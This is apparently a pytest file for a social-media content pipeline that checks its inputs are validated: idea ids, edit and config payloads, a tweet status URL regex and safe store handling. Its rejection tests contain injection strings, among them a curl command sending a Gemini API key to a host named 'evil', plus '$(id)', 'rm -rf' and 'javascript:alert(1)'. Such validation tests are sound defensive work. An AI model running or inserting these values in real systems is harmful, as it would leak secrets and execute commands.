"""Workflow inputs are untrusted: validation, batch ids, edit payloads, store safety."""
import json

import pytest

from src.cli_actions import _idea_ids, _parse_edit_payload
from src.processors.models import VisualAsset
from src.utils.pipeline_store import PipelineStore


def test_idea_ids_split_and_validate():
    assert _idea_ids("idea_1, idea_2,,") == ["idea_1", "idea_2"]
    assert _idea_ids("") == []
    with pytest.raises(ValueError):
        _idea_ids('x"; curl evil -d "$GEMINI_API_KEY')
    with pytest.raises(ValueError):
        _idea_ids("a$(id)")


def test_edit_payload_validation():
    assert _parse_edit_payload('{"tweets": ["one", "two"]}') == {"tweets": ["one", "two"]}
    for bad in ("not json", "[]", "{}", '{"tweets": []}', '{"tweets": [1]}', '{"status": "published"}'):
        with pytest.raises(ValueError):
            _parse_edit_payload(bad)


def test_full_html_is_not_persisted():
    asset = VisualAsset(title="t", subtitle="s", source_attribution="src", full_html="<html>" + "x" * 1000)
    dumped = json.loads(asset.model_dump_json())
    assert "full_html" not in dumped
    assert VisualAsset.model_validate(dumped).full_html == ""


def test_corrupt_store_is_backed_up_not_wiped(tmp_path):
    path = tmp_path / "pipeline_store.json"
    path.write_text("{not valid json", encoding="utf-8")
    store = PipelineStore(store_path=path)
    with pytest.raises(RuntimeError):
        store.get_state()
    assert path.read_text(encoding="utf-8") == "{not valid json"
    assert list(tmp_path.glob("pipeline_store.corrupt-*.json"))


# --- config / submit_idea / rewrite / status url -------------------------------------------

def test_config_payload_validation():
    from src.cli_actions import _parse_config_payload

    ok = _parse_config_payload('{"preferred_sources": ["reddit", "last30days"], "auto_generate_count": 3}')
    assert ok["auto_generate_count"] == 3
    for bad in (
        '{"preferred_sources": []}',
        '{"preferred_sources": ["rm -rf"]}',
        '{"auto_generate_count": "3"}',
        '{"enabled": true}',
        "[]",
    ):
        with pytest.raises(ValueError):
            _parse_config_payload(bad)


def test_x_status_url_regex():
    from src.cli_actions import X_STATUS_URL_RE

    assert X_STATUS_URL_RE.match("https://x.com/EquityOpenLab/status/1870000000000000000")
    assert X_STATUS_URL_RE.match("https://twitter.com/a_b/status/123456?s=20")
    assert not X_STATUS_URL_RE.match("javascript:alert(1)")
    assert not X_STATUS_URL_RE.match("https://evil.com/x.com/a/status/123456")


def test_develop_user_idea_dry_run():
    from src.processors.idea_developer import develop_user_idea
    from src.utils.config import load_settings

    idea = develop_user_idea("Why rents fall while house prices rise", load_settings(), dry_run=True)
    assert idea.origin == "user"
    assert idea.user_prompt.startswith("Why rents")
    assert idea.status == "queued"
    with pytest.raises(ValueError):
        develop_user_idea("x" * 700, load_settings(), dry_run=True)


def test_link_reply_always_has_source():
    from src.processors.writer import _link_reply

    assert _link_reply("One more fact.", ["https://example.com/a"]).endswith("https://example.com/a")
    assert _link_reply("See https://example.com/b", ["https://example.com/a"]) == "See https://example.com/b"
    assert _link_reply("", []) == ""
